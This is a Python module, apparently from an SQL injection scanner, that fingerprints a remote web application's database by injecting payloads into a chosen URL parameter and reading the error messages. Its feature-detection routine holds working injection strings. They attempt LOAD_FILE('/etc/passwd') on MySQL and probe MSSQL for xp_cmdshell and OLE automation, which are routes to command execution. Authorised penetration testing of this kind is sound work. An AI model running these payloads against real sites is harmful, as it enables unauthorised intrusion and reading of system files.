"""
SQLi database fingerprinting module.
Provides advanced techniques to identify database types and versions.
"""

import asyncio
import logging
import re
from typing import Any, Dict, List, Optional, Set, Tuple

import httpx

from src.utils.http_utils import get_headers

from .detectors.types import (
    DB_ERROR_PATTERNS,
    DB_FINGERPRINT,
    DatabaseType,
    get_payloads_by_db,
)

logger = logging.getLogger(__name__)


class DatabaseFingerprinter:
    """
    Class for fingerprinting database types and versions using
    advanced identification techniques.
    """

    def __init__(self, client: httpx.AsyncClient, session_manager=None):
        """
        Initialize the database fingerprinter.

        Args:
            client: HTTPX client for making requests
            session_manager: Optional session manager
        """
        self.client = client
        self.session_manager = session_manager
        self.fingerprints = {}  # Cache of fingerprinted URLs

    async def identify_db_from_error(
        self, response_text: str
    ) -> Tuple[Optional[DatabaseType], float, List[str]]:
        """
        Identify database type from error messages in response.

        Args:
            response_text: HTTP response text

        Returns:
            Tuple of (DatabaseType, confidence score, evidence list)
        """
        db_scores = {}
        evidence = []

        # Check each database type's error patterns
        for db_type, patterns in DB_ERROR_PATTERNS.items():
            db_scores[db_type] = 0
            for pattern in patterns:
                if re.search(pattern, response_text, re.IGNORECASE):
                    db_scores[db_type] += 1
                    evidence.append(f"Pattern match: {pattern}")

        # Determine the most likely database type
        if not db_scores or max(db_scores.values()) == 0:
            return None, 0, []

        most_likely_db = max(db_scores, key=db_scores.get)

        # Calculate confidence score (0-100)
        max_patterns = len(DB_ERROR_PATTERNS[most_likely_db])
        confidence = min(100, (db_scores[most_likely_db] / max_patterns) * 100)

        return most_likely_db, confidence, evidence

    async def active_fingerprint(
        self, url: str, param: str, method: str = "GET"
    ) -> Dict[str, Any]:
        """
        Actively fingerprint the database by sending targeted payloads.

        Args:
            url: Target URL
            param: Parameter to inject
            method: HTTP method (GET or POST)

        Returns:
            Dictionary with fingerprinting results
        """
        logger.info(
            f"Performing active database fingerprinting on {url}, param={param}"
        )

        # Cache key for this fingerprinting attempt
        cache_key = f"{url}:{param}:{method}"
        if cache_key in self.fingerprints:
            logger.debug(f"Using cached fingerprint for {url}")
            return self.fingerprints[cache_key]

        results = {
            "db_type": None,
            "db_version": None,
            "confidence": 0,
            "evidence": [],
            "features": set(),
        }

        # Try each database type's fingerprinting payloads
        for db_type in DatabaseType:
            if db_type == DatabaseType.GENERIC or db_type == DatabaseType.NOSQL:
                continue

            fingerprint_payloads = get_payloads_by_db(db_type)
            for payload in fingerprint_payloads:
                try:
                    headers = get_headers(
                        session_manager=self.session_manager, deterministic=True
                    )
                    params = {param: payload.value} if method == "GET" else None
                    data = {param: payload.value} if method == "POST" else None

                    logger.debug(f"Sending fingerprint payload: {payload.value}")

                    if method == "GET":
                        response = await self.client.get(
                            url, params=params, headers=headers
                        )
                    else:
                        response = await self.client.post(
                            url, params=None, data=data, headers=headers
                        )

                    # Check for database-specific patterns in the response
                    detected_db, conf, evid = await self.identify_db_from_error(
                        response.text
                    )

                    if detected_db and conf > results["confidence"]:
                        results["db_type"] = detected_db
                        results["confidence"] = conf
                        results["evidence"] = evid

                        # Try to extract version information
                        version_info = await self._extract_version_info(
                            response.text, detected_db
                        )
                        if version_info:
                            results["db_version"] = version_info
                            results[
                                "confidence"
                            ] += 10  # Boost confidence if we got version

                        # Check for specific database features
                        await self._detect_features(
                            url, param, method, detected_db, results
                        )

                except httpx.RequestError as e:
                    logger.error(f"HTTP request failed during fingerprinting: {e}")
                except Exception as e:
                    logger.error(f"Error in active fingerprinting: {e}")

                # Small delay to avoid overwhelming the server
                await asyncio.sleep(0.5)

        # Cache the results
        self.fingerprints[cache_key] = results

        # Log the findings
        if results["db_type"]:
            logger.info(
                f"Identified database: {results['db_type'].name}, "
                f"version: {results['db_version']}, confidence: {results['confidence']}%"
            )
        else:
            logger.info(f"Could not identify database type for {url}")

        return results

    async def _extract_version_info(
        self, response_text: str, db_type: DatabaseType
    ) -> Optional[str]:
        """
        Extract version information from response text.

        Args:
            response_text: HTTP response text
            db_type: Detected database type

        Returns:
            Version string if found, None otherwise
        """
        # Version patterns for different databases
        version_patterns = {
            DatabaseType.MYSQL: [
                r"MySQL\s+(\d+\.\d+\.\d+)",
                r"mysql_version\s*=\s*['\"]?(\d+\.\d+\.\d+)",
                r"for MySQL\s+(\d+\.\d+\.\d+)",
            ],
            DatabaseType.MSSQL: [
                r"Microsoft SQL Server\s+(\d+\.\d+\.\d+)",
                r"SQL Server\s+(\d+)",
                r"MSSQL\s+(\d+)",
            ],
            DatabaseType.POSTGRES: [
                r"PostgreSQL\s+(\d+\.\d+)",
                r"PostgreSQL\s+(\d+\.\d+\.\d+)",
            ],
            DatabaseType.ORACLE: [r"Oracle\s+(\d+\.\d+\.\d+\.\d+)", r"Oracle.*?(\d+g)"],
            DatabaseType.SQLITE: [r"SQLite\s+(\d+\.\d+\.\d+)"],
        }

        patterns = version_patterns.get(db_type, [])
        for pattern in patterns:
            match = re.search(pattern, response_text, re.IGNORECASE)
            if match:
                return match.group(1)

        return None

    async def _detect_features(
        self,
        url: str,
        param: str,
        method: str,
        db_type: DatabaseType,
        results: Dict[str, Any],
    ) -> None:
        """
        Detect supported database features.

        Args:
            url: Target URL
            param: Parameter to inject
            method: HTTP method
            db_type: Detected database type
            results: Results dictionary to update
        """
        feature_tests = {
            DatabaseType.MYSQL: [
                ("LOAD_FILE", "' AND LOAD_FILE('/etc/passwd') IS NOT NULL--"),
                ("UDF", "' AND (SELECT COUNT(*) FROM mysql.func)>=0--"),
                (
                    "Stored Procedures",
                    "' AND (SELECT COUNT(*) FROM information_schema.routines)>=0--",
                ),
            ],
            DatabaseType.MSSQL: [
                (
                    "xp_cmdshell",
                    "' AND CONVERT(INT, ISNULL(OBJECT_ID('master..xp_cmdshell'),0))>=0--",
                ),
                (
                    "Ole Automation",
                    "' AND CONVERT(INT, ISNULL(OBJECT_ID('master..sp_OACreate'),0))>=0--",
                ),
            ],
            DatabaseType.POSTGRES: [
                (
                    "PL/pgSQL",
                    "' AND EXISTS(SELECT lanname FROM pg_language WHERE lanname='plpgsql')--",
                ),
                (
                    "dblink",
                    "' AND EXISTS(SELECT * FROM pg_extension WHERE extname='dblink')--",
                ),
            ],
        }

        tests = feature_tests.get(db_type, [])
        for feature_name, test_payload in tests:
            try:
                headers = get_headers(
                    session_manager=self.session_manager, deterministic=True
                )
                params = {param: test_payload} if method == "GET" else None
                data = {param: test_payload} if method == "POST" else None

                if method == "GET":
                    response = await self.client.get(
                        url, params=params, headers=headers
                    )
                else:
                    response = await self.client.post(
                        url, params=None, data=data, headers=headers
                    )

                # Check if response indicates feature exists
                # This is a simplified check - in reality, we'd need more sophisticated analysis
                if not re.search(
                    r"error|exception|invalid|fail", response.text, re.IGNORECASE
                ):
                    results["features"].add(feature_name)

            except Exception:
                pass  # Ignore failures in feature detection

            # Small delay between requests
            await asyncio.sleep(0.3)
